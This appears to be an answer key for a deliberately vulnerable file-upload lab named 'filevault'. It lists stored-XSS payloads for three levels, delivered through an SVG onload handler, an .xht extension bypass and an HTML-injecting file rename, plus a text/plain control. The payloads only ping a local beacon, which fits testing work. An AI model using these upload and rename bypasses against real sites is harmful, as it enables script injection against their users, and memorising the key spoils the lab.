# filevault

### filevault-level1

`[POST] /filevault/level1/`

- payload: `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('/beacon/filevault-level1')"></svg>`
- body: multipart form field `file`, filename `payload.svg`, content is the SVG payload
- context: the artifact URL returned by the POST (`/filevault/level1/file/<token>`) serves the stored bytes as `image/svg+xml`; opening that URL executes the SVG `onload` handler

### filevault-level2

`[POST] /filevault/level2/`

- payload: `<html xmlns="http://www.w3.org/1999/xhtml"><head><script>fetch('/beacon/filevault-level2')</script></head><body></body></html>`
- body: multipart form field `file`, filename `payload.xht`, content is the XHTML payload
- context: `.html` and `.svg` are denied but `.xht` bypasses the extension check; the artifact URL serves `application/xhtml+xml` and the well-formed script executes on direct navigation

### filevault-level3

`[POST] /filevault/level3/` then `[POST] /filevault/level3/rename`

- payload: `<img src=x onerror="fetch('/beacon/filevault-level3')">.txt`
- body: first upload any small file through multipart field `file`; then submit form field `token` from the upload response and `new_name` set to the payload
- context: initial upload strips angle brackets from the client filename, but rename does not; the file-manager listing renders the stored filename as raw HTML

### filevault-level4

`[POST] /filevault/level4/`

- payload: `no payload — control`
- body: multipart form field `file`, filename `payload.svg`, with the same SVG bytes as level1
- context: the artifact is served as `text/plain` with `Content-Disposition: attachment`, so the browser downloads/displays inert text rather than parsing an active SVG document
